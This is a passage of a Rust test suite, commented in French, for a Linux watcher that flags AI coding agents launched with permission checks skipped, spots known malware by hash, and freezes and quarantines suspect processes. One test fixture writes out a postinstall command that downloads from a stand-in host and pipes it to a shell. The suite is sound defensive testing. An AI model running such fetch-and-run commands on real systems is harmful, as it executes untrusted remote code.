            ..en_marche(200, "claude", Some("claude --dangerously-skip-permissions"))
        };
        let l = porter_lancement(
            &mut t,
            200,
            Lu {
                tenu: None,
                enfants: None,
                lecture: Lecture::Complet(agent),
            },
            &non,
            &encore,
        );
        assert_eq!(l.relectures, 3);
        assert_eq!(debiter_relectures(&mut rafale, l.relectures), 3);
        assert_eq!(rafale.1, 3);
    }

    /// 70 shells emboîtés ET des arguments coupés sans drapeau vu : deux inconnues font une alerte grave, jamais une
    /// information muette.
    #[test]
    fn arguments_et_lignee_non_lus_grave() {
        use crate::machine::agents_ia::lancement::{Argv, EtatArgv};
        let tous = |_: u32| true;
        let mut t = Table::default();
        let lu = |pid: u32, parent: u32, nom: &str| EnMarche {
            parent: Some(parent),
            ..en_marche(pid, nom, Some(nom))
        };
        t.lancement(10, Some(&lu(10, 1, "npm")), false, false, &tous);
        for pid in 11..=80u32 {
            t.lancement(pid, Some(&lu(pid, pid - 1, "sh")), false, false, &tous);
        }
        let mut agent = EnMarche {
            parent: Some(80),
            ..en_marche(81, "claude", Some("claude -p x"))
        };
        agent.argv = Some(Argv {
            args: vec!["claude".to_string(), "-p".to_string()],
            etat: EtatArgv::Coupe,
        });
        t.lancement(81, Some(&agent), false, false, &tous);
        let relire = |pid: u32| {
            Some(Relu {
                p: en_marche(pid, "sh", Some("sh -c x")),
                debut: u64::from(pid),
            })
        };
        let l = Lance {
            ancetres: t.ancetres(81),
            relectures: ANCETRES_RELUS_MAX,
            ..lance(Lecture::Complet(agent), &["sh", "claude"], false)
        };
        let a = juger_agent(&l, Some(1000), &relire).unwrap();
        assert!(a.grave, "{a:?}");
        assert_eq!(cle_des_normales(&a.cle), "agent|Claude Code|non-verifie|lignee-non-lue");
        assert!(
            a.texte.contains("aussi longue") && a.texte.contains("long texte"),
            "{}",
            a.texte
        );
    }

    /// Une lignée courte que la rafale n'a pas laissé relire : le texte dit la rafale, pas une lignée « aussi
    /// longue » ; la clé du débit nomme la cause, pas le numéro de l'agent (une alerte par cause en 6 heures).
    #[test]
    fn lignee_non_relue_par_la_rafale() {
        let l = |pid: u32| Lance {
            pid,
            ancetres: vec![
                (299, "bash".to_string()),
                (298, "sh".to_string()),
                (297, "bash".to_string()),
            ],
            relectures: 0,
            ..lance(
                Lecture::Complet(en_marche(pid, "claude", Some("claude --dangerously-skip-permissions"))),
                &["bash", "claude"],
                false,
            )
        };
        let a = juger_agent(&l(300), Some(100), &|_| None).unwrap();
        assert!(
            a.grave && a.cle.starts_with("agent|Claude Code|lignee-non-lue"),
            "{a:?}"
        );
        assert!(
            !a.texte.contains("aussi longue") && a.texte.contains("Trop de lancements à la fois"),
            "{}",
            a.texte
        );
        let b = juger_agent(&l(301), Some(100), &|_| None).unwrap();
        assert_eq!(a.cle, b.cle);
        assert!(a.cle.ends_with("|@rafale"), "{}", a.cle);
    }

    /// Une normale posée à la main (ou par une version d'avant) pour une alerte d'agent à la lignée non lue, sous ses
    /// deux formes, ne la tait pas : elle est notée quand même.
    #[test]
    fn lignee_non_lue_jamais_tue_par_une_normale() {
        let ancetres = vec![
            (299, "bash".to_string()),
            (298, "sh".to_string()),
            (297, "bash".to_string()),
        ];
        let drapeau = Lance {
            pid: 9611,
            ancetres: ancetres.clone(),
            relectures: 0,
            ..lance(
                Lecture::Complet(en_marche(9611, "claude", Some("claude --dangerously-skip-permissions"))),
                &["bash", "claude"],
                false,
            )
        };
        let mut agent = en_marche(9612, "claude", Some("claude -p x"));
        agent.argv = Some(crate::machine::agents_ia::lancement::Argv {
            args: vec!["claude".to_string(), "-p".to_string()],
            etat: crate::machine::agents_ia::lancement::EtatArgv::Coupe,
        });
        let coupe = Lance {
            pid: 9612,
            ancetres,
            relectures: 0,
            ..lance(Lecture::Complet(agent), &["bash", "claude"], false)
        };
        let mut etat = Etat::default();
        let mut debit = Debit::default();
        for (l, cle) in [
            (drapeau, "agent|Claude Code|lignee-non-lue"),
            (coupe, "agent|Claude Code|non-verifie|lignee-non-lue"),
        ] {
            let a = juger_agent(&l, Some(100), &|_| None).unwrap();
            assert!(a.grave && cle_des_normales(&a.cle) == cle, "{a:?}");
            crate::protection::normales::declarer(
                &crate::protection::normales::cle_veilleur(cle),
                "veilleur",
                &a.titre,
                &a.texte,
            )
            .unwrap();
            noter(&a, &mut etat, &mut debit);
            assert!(
                tableau::alertes()
                    .iter()
                    .any(|x| x.texte.contains(&format!("(PID {})", l.pid))),
                "{cle} : tue par une normale posée à la main"
            );
        }
    }

    /// Un programme lancé dont l'empreinte est connue (MalwareBazaar) est certain, jugé sur l'inode qu'il tourne ; un
    /// programme de Vanguard, jamais ; sans l'inode tenu (parti, non lu), le jugement de COM-PRG-001 seul.
    #[test]
    fn empreinte_connue_vue_au_lancement() {
        use crate::protection::sources::{Certitude, tests as s};
        let dossier = crate::essais::temporaire().join(format!("vanguard-veilleur-empreinte-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dossier);
        std::fs::create_dir_all(&dossier).unwrap();
        let Some(fichier) = s::programme_jetable(&dossier, "facture", b"charge inventee") else {
            let _ = std::fs::remove_dir_all(&dossier);
            return crate::essais::saute("sleep absent");
        };
        let empreinte = crate::protection::empreintes::sha256(&fichier).unwrap();
        let mut fichiers = crate::protection::sources::Fichiers::pour_essai(vec![empreinte]);
        let mut enfant = s::lancer_jetable(&fichier);
        let tenu = s::tenir_quand_lance(enfant.id(), &fichier);
        let programme = EnMarche {
            chemin: Some(fichier.to_string_lossy().into_owned()),
            ..en_marche(enfant.id(), "facture", Some("facture"))
        };
        let avec = |tenu, de_vanguard| Lance {
            tenu,
            ..lance(Lecture::Complet(programme.clone()), &["bash"], de_vanguard)
        };
        let verdicts = (
            juger_lance_avec(&avec(tenu, false), &mut fichiers),
            juger_lance_avec(&avec(s::tenir_quand_lance(enfant.id(), &fichier), true), &mut fichiers),
            juger_lance_avec(&avec(None, false), &mut fichiers),
        );
        let _ = enfant.kill();
        let _ = enfant.wait();
        let _ = std::fs::remove_dir_all(&dossier);
        assert_eq!(
            verdicts,
            (Some(Juge::Certain(Certitude::Empreinte, Some(empreinte))), None, None)
        );
    }

    /// La décision d'arrêter : les garde-fous (système, critique, session) passent avant tout, puis le compte, puis
    /// l'accord et la protection active ; tout réuni, arrêter.
    #[test]
    fn decision_d_arret() {
        let tout = Faits {
            du_compte: true,
            place_du_compte: true,
            accord: true,
            permis: true,
            ..Faits::default()
        };
        assert_eq!(decider(tout), Ok(()));
        assert_eq!(decider(Faits { systeme: true, ..tout }), Err(Exception::Systeme));
        assert_eq!(decider(Faits { critique: true, ..tout }), Err(Exception::Critique));
        assert_eq!(decider(Faits { session: true, ..tout }), Err(Exception::Session));
        assert_eq!(
            decider(Faits {
                du_compte: false,
                ..tout
            }),
            Err(Exception::AutreCompte)
        );
        assert_eq!(decider(Faits { accord: false, ..tout }), Err(Exception::PasDAccord));
        assert_eq!(decider(Faits { permis: false, ..tout }), Err(Exception::PasPermis));
        // Un garde-fou l'emporte sur tout le reste, et l'autre compte sur l'accord.
        assert_eq!(
            decider(Faits {
                systeme: true,
                session: true,
                du_compte: false,
                ..tout
            }),
            Err(Exception::Systeme)
        );
        assert_eq!(
            decider(Faits {
                du_compte: false,
                accord: false,
                permis: false,
                ..tout
            }),
            Err(Exception::AutreCompte)
        );
        assert_eq!(decider(Faits::default()), Err(Exception::AutreCompte));
        // Chaque exception se dit, dans les deux langues.
        for e in [
            Exception::Systeme,
            Exception::Critique,
            Exception::Session,
            Exception::AutreCompte,
            Exception::HorsDuCompte,
            Exception::PasDAccord,
            Exception::PasPermis,
            Exception::SansChemin,
        ] {
            assert_ne!(pourquoi_pas_arrete(e), "");
        }
    }

    /// Sous les essais, seul un programme du dossier des essais peut être gelé : jamais un autre de l'ordinateur.
    #[test]
    fn un_essai_n_arrete_que_dans_son_dossier() {
        let dossier = std::fs::canonicalize(crate::essais::temporaire()).unwrap();
        let dedans = dossier.join("x").join("prog");
        assert!(arret_permis_en_essai(&dedans.to_string_lossy()));
        assert!(!arret_permis_en_essai(
            &dossier.join("x/../../../prog").to_string_lossy()
        ));
        assert!(!arret_permis_en_essai("/usr/bin/sleep"));
        assert!(!arret_permis_en_essai("prog"));
        let moi = std::env::current_exe().unwrap();
        assert!(!arret_permis_en_essai(&moi.to_string_lossy()));
    }

    /// Le processus jugé n'est arrêté que s'il est encore lui (même départ : pas un numéro repris ; même inode lancé :
    /// pas un autre exec), et son fichier ne va en quarantaine que si le chemin désigne encore l'inode lancé (un
    /// fichier mis à sa place n'est jamais touché).
    #[test]
    fn course_de_pid_et_fichier_remplace() {
        use crate::protection::sources::{Certitude, tests as s};
        let d = crate::essais::temporaire().join(format!("vanguard-veilleur-course-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let Some(f) = s::programme_jetable(&d, "course", b"course") else {
            let _ = std::fs::remove_dir_all(&d);
            return crate::essais::saute("sleep absent");
        };
        let mut enfant = s::lancer_jetable(&f);
        let tenu = s::tenir_quand_lance(enfant.id(), &f);
        let chemin = std::fs::canonicalize(&f).unwrap().to_string_lossy().into_owned();
        let vu = tenu.as_ref().map(|t| {
            let mut repris = crate::socle::processus::tenir(t.pid).unwrap();
            repris.debut = repris.debut.wrapping_add(1);
            let meme_avant = meme_inode(&chemin, t);
            // Le fichier effacé puis un autre mis à sa place : le processus tourne toujours l'inode lancé.
            let _ = std::fs::remove_file(&f);
            std::fs::write(&f, b"autre fichier").unwrap();
            (
                toujours_le_meme(t),
                toujours_le_meme(&repris),
                meme_avant,
                meme_inode(&chemin, t),
                arreter_certain(&repris, "course", &chemin, Certitude::Essai),
                crate::socle::processus::est_gele(t.pid),
            )
        });
        let _ = enfant.kill();
        let _ = enfant.wait();
        let _ = std::fs::remove_dir_all(&d);
        let (meme, repris, meme_avant, meme_apres, issue, gele) = vu.expect("le programme lancé ne se tient pas");
        assert!(meme && !repris, "un départ différent est un autre processus");
        assert!(
            meme_avant && !meme_apres,
            "le fichier remis à sa place n'est pas celui lancé"
        );
        assert!(matches!(issue, reponse::Issue::Refuse(_)), "{issue:?}");
        assert_eq!(gele, Some(false), "rien n'est gelé pour un numéro repris");
    }

    #[test]
    fn copies_distinguent_processus_absent_et_liste_illisible() {
        let d = crate::essais::temporaire().join(format!("copies-liste-{}", std::process::id()));
        let (copies, partiel) = copies_dans(&d, (1, 2), 1200);
        assert!(partiel && copies.is_empty());
        std::fs::create_dir(&d).unwrap();
        assert_eq!(copies_dans(&d, (1, 2), 1200), (Vec::new(), false));
        std::fs::remove_dir(&d).unwrap();
    }

    #[test]
    fn copies_gardent_les_voisines_et_signalent_les_trous() {
        use std::os::unix::fs::MetadataExt;
        let d = crate::essais::temporaire().join(format!("copies-voisines-{}", std::process::id()));
        std::fs::create_dir(&d).unwrap();
        let exe = d.join("programme");
        std::fs::write(&exe, b"fictif").unwrap();
        let m = std::fs::metadata(&exe).unwrap();
        let inode = (m.dev(), m.ino());
        let status = "Uid:\t1200 1200 1200 1200\n";
        for n in ["45", "47", "49"] {
            let p = d.join(n);
            std::fs::create_dir(&p).unwrap();
            std::fs::write(p.join("comm"), "exemple\n").unwrap();
            std::fs::write(p.join("status"), status).unwrap();
            std::os::unix::fs::symlink(&exe, p.join("exe")).unwrap();
        }
        // Une copie d'un autre compte est exclue. Le refus normal de son lien n'est pas une lacune.
        std::fs::write(d.join("49/status"), "Uid: 1300 1300 1300 1300\n").unwrap();
        std::fs::remove_file(d.join("49/exe")).unwrap();
        let deux = vec![
            (45, "exemple".into(), Some(exe.clone())),
            (47, "exemple".into(), Some(exe.clone())),
        ];
        assert_eq!(copies_dans(&d, inode, 1200), (deux.clone(), false));
        let une = vec![deux[0].clone()];
        std::fs::remove_file(d.join("47/status")).unwrap();
        assert_eq!(copies_dans(&d, inode, 1200), (une.clone(), true));
        std::fs::write(d.join("47/status"), "Uid: 1200 1200\n").unwrap();
        assert_eq!(copies_dans(&d, inode, 1200), (une.clone(), true));
        std::fs::write(d.join("47/status"), "Uid: 1200 0 0 0\n").unwrap();
        assert_eq!(copies_dans(&d, inode, 1200), (une.clone(), false));
        std::fs::write(d.join("47/status"), status).unwrap();
        std::fs::remove_file(d.join("47/exe")).unwrap();
        assert_eq!(copies_dans(&d, inode, 1200), (une.clone(), true));
        let autre = d.join("autre");
        std::fs::write(&autre, b"fictif").unwrap();
        std::os::unix::fs::symlink(autre, d.join("47/exe")).unwrap();
        assert_eq!(copies_dans(&d, inode, 1200), (une, false));
        std::fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn copies_nom_illisible_ne_vaut_pas_couverture_complete() {
        use std::os::unix::fs::MetadataExt;
        let d = crate::essais::temporaire().join(format!("copies-nom-{}", std::process::id()));
        std::fs::create_dir(&d).unwrap();
        let p = d.join("55");
        std::fs::create_dir(&p).unwrap();
        let exe = d.join("programme");
        std::fs::write(&exe, b"fictif").unwrap();
        std::os::unix::fs::symlink(&exe, p.join("exe")).unwrap();
        std::fs::write(p.join("status"), "Uid: 1200 1200 1200 1200").unwrap();
        let m = std::fs::metadata(&exe).unwrap();
        let (copies, partiel) = copies_dans(&d, (m.dev(), m.ino()), 1200);
        assert!(partiel && copies.is_empty());
        std::fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn copies_numero_nul_ou_nom_vide_exclus() {
        use std::os::unix::fs::MetadataExt;
        let d = crate::essais::temporaire().join(format!("copies-invalides-{}", std::process::id()));
        std::fs::create_dir(&d).unwrap();
        let exe = d.join("programme");
        std::fs::write(&exe, b"fictif").unwrap();
        for (pid, nom) in [("0", "exemple"), ("37", "\n")] {
            let p = d.join(pid);
            std::fs::create_dir(&p).unwrap();
            std::os::unix::fs::symlink(&exe, p.join("exe")).unwrap();
            std::fs::write(p.join("status"), "Uid: 1200 1200 1200 1200").unwrap();
            std::fs::write(p.join("comm"), nom).unwrap();
        }
        let m = std::fs::metadata(&exe).unwrap();
        let (copies, partiel) = copies_dans(&d, (m.dev(), m.ino()), 1200);
        assert!(partiel && copies.is_empty());
        std::fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn copies_reserve_sur_le_resultat_sans_changer_le_geste() {
        use reponse::Issue;
        let mot = tr!("incomplète", "incomplete");
        let Issue::Arrete(texte) = signaler_copies(Issue::Arrete("preuve".into()), false) else {
            unreachable!()
        };
        assert_eq!(texte, "preuve");
        let Issue::Arrete(texte) = signaler_copies(Issue::Arrete("preuve".into()), true) else {
            unreachable!()
        };
        assert!(texte.contains("preuve") && texte.contains(mot));
        let Issue::Refuse(texte) = signaler_copies(Issue::Refuse("refus".into()), true) else {
            unreachable!()
        };
        assert!(texte.contains("refus") && texte.contains(mot));
        let issue = Issue::Gele {
            raison: "garde".into(),
            geles: vec![41, 45],
        };
        let Issue::Gele { raison, geles } = signaler_copies(issue, true) else {
            unreachable!()
        };
        assert!(raison.contains("garde") && raison.contains(mot));
        assert_eq!(geles, [41, 45]);
    }

    /// Les processus qui tournent l'inode `inode` (appareil, numéro), quel que soit leur parent.
    fn qui_tourne(inode: (u64, u64)) -> Vec<u32> {
        use std::os::unix::fs::MetadataExt;
        crate::socle::processus::pids()
            .unwrap_or_default()
            .into_iter()
            .filter(|p| std::fs::metadata(format!("/proc/{p}/exe")).is_ok_and(|e| (e.dev(), e.ino()) == inode))
            .collect()
    }

    /// L'essai réel, sans VM ni root : une copie jetable d'un programme du système, avec la marque d'essai construite
    /// à l'exécution, lancée HORS de la lignée de l'essai (`setsid -f` : ce qui descend de Vanguard est intouchable),
    /// est jugée certaine, gelée, puis arrêtée et mise en quarantaine par le même chemin que le rançongiciel. Rien
    /// d'autre ne peut l'être : sous les essais, le gel et l'arrêt refusent tout chemin hors du dossier des essais.
    #[test]
    fn le_veilleur_gele_et_arrete_l_enfant_marque() {
        use crate::protection::sources::{Certitude, marque_d_essai, tests as s};
        let d = crate::essais::temporaire().join(format!("vanguard-veilleur-arret-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let Some(f) = s::programme_jetable(&d, "essai-marque", &marque_d_essai()) else {
            let _ = std::fs::remove_dir_all(&d);
            return crate::essais::saute("sleep absent");
        };
        let f = std::fs::canonicalize(&f).unwrap();
        let inode = {
            use std::os::unix::fs::MetadataExt;
            let m = std::fs::metadata(&f).unwrap();
            (m.dev(), m.ino())
        };
        let mut pid = None;
        for _ in 0..50 {
            // ETXTBSY (un autre essai lance un programme au même moment) : setsid échoue, on relance.
            let lance = std::process::Command::new("setsid")
                .arg("-f")
                .arg(&f)
                .arg("30")
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .status();
            if lance.is_err() {
                break;
            }
            for _ in 0..20 {
                pid = qui_tourne(inode).first().copied();
                if pid.is_some() {
                    break;
                }
                std::thread::sleep(Duration::from_millis(10));
            }
            if pid.is_some() {
                break;
            }
        }
        // Tout ce qui tourne ce fichier, et lui seul, est tué à la fin, quoi qu'il arrive (même mis en quarantaine).
        let nettoyer = || {
            for p in qui_tourne(inode) {
                let _ = std::process::Command::new("kill")
                    .arg("-KILL")
                    .arg(p.to_string())
                    .status();
            }
        };
        let Some(pid) = pid else {
            let _ = std::fs::remove_dir_all(&d);
            return crate::essais::saute("setsid absent ou l'enfant ne se lance pas");
        };
        let Some(tenu) = s::tenir_quand_lance(pid, &f) else {
            nettoyer();
            let _ = std::fs::remove_dir_all(&d);
            panic!("l'enfant lancé ne se tient pas");
        };
        let chemin = f.to_string_lossy().into_owned();
        let nom = crate::socle::processus::nom_court(pid).unwrap_or_default();
        let l = Lance {
            tenu: Some(tenu),
            ..lance(
                Lecture::Complet(EnMarche {
                    chemin: Some(chemin.clone()),
                    ..en_marche(pid, &nom, Some(&chemin))
                }),
                &[],
                false,
            )
        };
        let tenu = l.tenu.as_ref().unwrap();
        let mut sans_liste = crate::protection::sources::Fichiers::de(None);
        let juge = juger_lance_avec(&l, &mut sans_liste);
        let faits = faits_de(pid, &nom, &chemin, tenu);
        if faits.session {
            nettoyer();
            let _ = std::fs::remove_dir_all(&d);
            return crate::essais::saute("session à distance ouverte : rien n'est arrêté sous elle");
        }
        let decision = decider(Faits {
            accord: true,
            permis: true,
            ..faits
        });
        let issue = arreter_certain(tenu, &nom, &chemin, Certitude::Essai);
        // Arrêté : le processus n'est plus là (ou n'est plus qu'un zombie que son nouveau parent va relever).
        let mut parti = false;
        for _ in 0..300 {
            parti = crate::socle::processus::debut(pid) != Some(tenu.debut)
                || crate::socle::lire_texte(format!("/proc/{pid}/stat"))
                    .ok()
                    .and_then(|s| crate::socle::processus::etat_du_stat(&s))
                    == Some('Z');
            if parti {
                break;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        let encore_la = f.exists();
        nettoyer();
        let _ = std::fs::remove_dir_all(&d);
        assert!(
            matches!(juge, Some(Juge::Certain(Certitude::Essai, Some(_)))),
            "{juge:?}"
        );
        assert!(faits.du_compte && !faits.systeme && !faits.critique, "{faits:?}");
        assert_eq!(decision, Ok(()));
        assert!(matches!(issue, reponse::Issue::Arrete(_)), "{issue:?}");
        assert!(parti, "l'enfant tourne encore");
        assert!(!encore_la, "le fichier n'est pas en quarantaine");
    }

    /// Lance `n` fois la copie `f` (d'inode `inode`) hors de la lignée de l'essai (`setsid -f`), et rend les PID qui
    /// la tournent, dans l'ordre de leur départ.
    fn lancer_hors_lignee(f: &std::path::Path, inode: (u64, u64), n: usize) -> Vec<u32> {
        for _ in 0..50 {
            if qui_tourne(inode).len() >= n {
                break;
            }
            // ETXTBSY (un autre essai lance un programme au même moment) : setsid échoue, on relance.
            let lance = std::process::Command::new("setsid")
                .arg("-f")
                .arg(f)
                .arg("30")
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .status();
            if lance.is_err() {
                break;
            }
            for _ in 0..20 {
                if qui_tourne(inode).len() >= n {
                    break;
                }
                std::thread::sleep(Duration::from_millis(10));
            }
        }
        let mut pids = qui_tourne(inode);
        pids.sort_by_key(|p| crate::socle::processus::debut(*p));
        pids
    }

    /// Le processus `pid`, parti à `debut`, a-t-il fini (ou n'est-il plus qu'un zombie) dans les 3 secondes ?
    fn finit(pid: u32, debut: u64) -> bool {
        for _ in 0..300 {
            if crate::socle::processus::debut(pid) != Some(debut)
                || crate::socle::lire_texte(format!("/proc/{pid}/stat"))
                    .ok()
                    .and_then(|s| crate::socle::processus::etat_du_stat(&s))
                    == Some('Z')
            {
                return true;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        false
    }

    /// Relecture (renommage et démonisation) : deux copies en marche du même fichier marqué, l'une hors de la lignée
    /// de l'autre (comme l'enfant d'un `daemon()`, dont le parent est mort), puis le fichier renommé avant l'arrêt
    /// (comme le ferait le programme lui-même). Les deux sont arrêtées, et le fichier, sous son nouveau nom, va en
    /// quarantaine : le programme se reconnaît à son inode, pas à son chemin, et rien n'est gelé puis repris.
    #[test]
    fn renomme_et_demonise_arrete_quand_meme() {
        use crate::protection::sources::{Certitude, marque_d_essai, tests as s};
        use std::os::unix::fs::MetadataExt;
        let d = crate::essais::temporaire().join(format!("vanguard-veilleur-renomme-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let Some(f) = s::programme_jetable(&d, "essai-renomme", &marque_d_essai()) else {
            let _ = std::fs::remove_dir_all(&d);
            return crate::essais::saute("sleep absent");
        };
        let f = std::fs::canonicalize(&f).unwrap();
        let m = std::fs::metadata(&f).unwrap();
        let inode = (m.dev(), m.ino());
        let nettoyer = || {
            for p in qui_tourne(inode) {
                let _ = std::process::Command::new("kill")
                    .arg("-KILL")
                    .arg(p.to_string())
                    .status();
            }
            let _ = std::fs::remove_dir_all(&d);
        };
        let pids = lancer_hors_lignee(&f, inode, 2);
        if pids.len() < 2 {
            nettoyer();
            return crate::essais::saute("setsid absent ou les copies ne se lancent pas");
        }
        let (racine, copie) = (pids[0], pids[1]);
        let debut_copie = crate::socle::processus::debut(copie).unwrap_or_default();
        let Some(tenu) = s::tenir_quand_lance(racine, &f) else {
            nettoyer();
            panic!("la copie lancée ne se tient pas");
        };
        let chemin = f.to_string_lossy().into_owned();
        let nom = crate::socle::processus::nom_court(racine).unwrap_or_default();
        if faits_de(racine, &nom, &chemin, &tenu).session {
            nettoyer();
            return crate::essais::saute("session à distance ouverte : rien n'est arrêté sous elle");
        }
        let hors_lignee = !veille::lignee_de(racine).iter().any(|m| m.0 == copie);
        let dans_le_gel = lignee_a_geler(racine, inode, &std::cell::Cell::new(false))
            .iter()
            .any(|m| m.0 == copie);
        let renomme = f.with_file_name("essai-renomme-ailleurs");
        std::fs::rename(&f, &renomme).unwrap();
        let issue = arreter_certain(&tenu, &nom, &chemin, Certitude::Essai);
        let racine_partie = finit(racine, tenu.debut);
        let copie_partie = finit(copie, debut_copie);
        let ancien_la = f.exists();
        let renomme_la = renomme.exists();
        nettoyer();
        assert!(hors_lignee, "la copie ne doit pas descendre de la racine");
        assert!(dans_le_gel, "la copie hors lignée n'est pas gelée avec la racine");
        assert!(matches!(issue, reponse::Issue::Arrete(_)), "{issue:?}");
        assert!(racine_partie, "le programme renommé tourne encore");
        assert!(copie_partie, "la copie hors lignée tourne encore");
        assert!(!ancien_la && !renomme_la, "le fichier renommé n'est pas en quarantaine");
    }

    /// Relecture (P11) : seul un fichier du compte, posé dans ses dossiers, s'arrête tout seul ; jamais un fichier de
    /// root ou d'un autre compte, ni /opt, /usr/local, /nix, ni un dossier d'installation du compte (Steam, Flatpak,
    /// Snap, Lutris, Bottles), ni un AppImage monté ; un chemin relatif ou avec « .. » non plus.
    #[test]
    fn place_du_compte_seulement_ses_dossiers() {
        use std::path::Path;
        let maison = Some(Path::new("/home/alice"));
        let p = |c: &str, proprio: u32| place_du_compte(Path::new(c), proprio, 1000, maison, None);
        for oui in [
            "/home/alice/Téléchargements/facture.bin",
            "/home/alice/.cache/x/y",
            "/home/alice/.local/bin/outil",
            "/tmp/a",
            "/var/tmp/b/c",
            "/dev/shm/d",
            "/run/user/1000/e",
        ] {
            assert!(p(oui, 1000), "{oui}");
        }
        for non in [
            "/opt/discord/Discord",
            "/usr/local/bin/x",
            "/nix/store/abc/bin/x",
            "/var/lib/flatpak/app/x",
            "/usr/bin/ls",
            "/home/alice/.local/share/Steam/steamapps/common/Jeu/jeu",
            "/home/alice/.steam/root/x",
            "/home/alice/.var/app/org.x/y",
            "/home/alice/.local/share/flatpak/app/x",
            "/home/alice/snap/x/y",
            "/home/alice/.local/share/lutris/runners/x",
            "/home/alice/.local/share/bottles/x",
            "/tmp/.mount_ApplicXyz/AppRun",
            "/run/user/1001/e",
            "/home/bob/x",
            "/home/alice/../bob/x",
            "relatif/x",
        ] {
            assert!(!p(non, 1000), "{non}");
        }
        // Au compte, mais d'un autre propriétaire (root, un autre compte) : jamais.
        assert!(!p("/home/alice/x", 0));
        assert!(!p("/tmp/a", 1001));
        // Sans dossier personnel connu (ou « / »), les dossiers temporaires seulement.
        assert!(place_du_compte(Path::new("/tmp/a"), 1000, 1000, None, None));
        assert!(!place_du_compte(Path::new("/home/alice/x"), 1000, 1000, None, None));
        assert!(!place_du_compte(
            Path::new("/opt/x"),
            1000,
            1000,
            Some(Path::new("/")),
            None
        ));
        // Le dossier des essais compte, sous les essais seulement.
        assert!(place_du_compte(
            Path::new("/e/x"),
            1000,
            1000,
            None,
            Some(Path::new("/e"))
        ));
        // La décision : hors des dossiers du compte, une alerte seulement, même avec l'accord.
        let tout = Faits {
            du_compte: true,
            place_du_compte: true,
            accord: true,
            permis: true,
            ..Faits::default()
        };
        assert_eq!(decider(tout), Ok(()));
        assert_eq!(
            decider(Faits {
                place_du_compte: false,
                ..tout
            }),
            Err(Exception::HorsDuCompte)
        );
        assert!(pourquoi_pas_arrete(Exception::HorsDuCompte).contains("installé"));
    }

    /// Relecture (normales et débit) : une alerte « lancé » déclarée normale ne tait que le non-arrêt ; l'arrêt est
    /// dit sous sa propre clé, et passe par le débit : une boucle de copies arrêtées ne fait que 3 notifications par
    /// tranche de 10 minutes, puis le journal se tait et compte.
    #[test]
    fn normale_et_debit_de_l_arret() {
        assert_eq!(cle_d_issue("r|/x", true, false), None);
        assert_eq!(cle_d_issue("r|/x", false, false).as_deref(), Some("r|/x"));
        assert_eq!(cle_d_issue("r|/x", true, true).as_deref(), Some("arret|r|/x"));
        assert_eq!(cle_d_issue("r|/x", false, true).as_deref(), Some("arret|r|/x"));
        let mut debit = Debit::default();
        let mut notifiees = 0;
        let mut tues = 0;
        for i in 0..40 {
            let cle = cle_d_issue(&format!("r|/tmp/copie-{i}"), false, true).unwrap();
            match debit.decider(&cle, true, 1_000) {
                Decision::Noter { notifier: true } => notifiees += 1,
                Decision::Noter { notifier: false } | Decision::Repete => {}
                Decision::Taire => tues += 1,
            }
        }
        assert_eq!(notifiees, NOTIFICATIONS);
        assert_eq!(tues, 40 - JOURNAL_PAR_HEURE);
        assert_eq!(debit.resume(1_000), Some(30));
    }

    /// Relecture (accord) : un refus de l'arrêt du malware connu est noté (`Arretee`) et n'est pas redemandé ; la
    /// question suivante est alors « couper le veilleur », jamais posée juste après le refus.
    #[test]
    fn refus_de_l_arret_note_et_pas_redemande() {
        use crate::voulues::{Souvenir, noter_dans, souvenir_dans};
        let d = crate::essais::temporaire().join(format!("vanguard-veilleur-refus-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let avant = souvenir_dans(&d, Defense::ArretVeilleur);
        noter_dans(&d, Defense::ArretVeilleur, false, false).unwrap();
        let apres = souvenir_dans(&d, Defense::ArretVeilleur);
        let _ = std::fs::remove_dir_all(&d);
        assert_eq!(suite_si_actif(&avant), SuiteActif::ProposerArret);
        assert!(matches!(apres, Souvenir::Arretee(_)), "{apres:?}");
        assert_eq!(suite_si_actif(&apres), SuiteActif::ProposerCoupure);
        assert_eq!(
            suite_si_actif(&Souvenir::Voulue(String::new())),
            SuiteActif::ProposerCoupure
        );
    }

    fn lance(lecture: Lecture, lignee: &[&str], de_vanguard: bool) -> Lance {
        Lance {
            pid: 300,
            parent: Some(299),
            lecture,
            lignee: lignee.iter().map(|n| (*n).to_string()).collect(),
            ancetres: Vec::new(),
            relectures: ANCETRES_RELUS_MAX,
            de_vanguard,
            tenu: None,
        }
    }

    /// Ce que la porte MCP garde d'un texte (`porte_mcp::vues::texte_externe`).
    fn lu_par_la_porte(brut: &str) -> String {
        crate::porte_mcp::texte_externe(brut)["texte_externe"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    }

    /// 9e passe, R9-VUES-1 : un faux « (PID 5) ( » dans un nom de la lignée ou dans le nom d'un rançongiciel ouvrait
    /// pour la porte MCP un extrait de commande jamais fermé : tout le reste de l'alerte devenait « … ».
    #[test]
    fn r9_vues_1_un_faux_pid_dans_un_nom_ne_cache_pas_l_alerte() {
        let noms = ["z (PID 5) (", "(PID 5) (", "z \"(PID 5) (", "z （PID 5） ("];
        for anglais in [false, true] {
            let langue = |f: &dyn Fn() -> String| if anglais { crate::langue::en_anglais(f) } else { f() };
            let (suite_lignee, suite_rancon) = if anglais {
                ("seen at start", "Cut the Internet")
            } else {
                ("vu au lancement", "Coupez Internet")
            };
            for nom in noms {
                let postinstall = en_marche(300, "sh", Some("sh -c curl https://x.example/a | sh"));
                let texte = langue(&|| {
                    juger_lance(&lance(
                        Lecture::Complet(postinstall.clone()),
                        &[nom, "node", "sh"],
                        false,
                    ))
                    .map_or_default(|a| a.texte)
                });
                let lu = lu_par_la_porte(&texte);
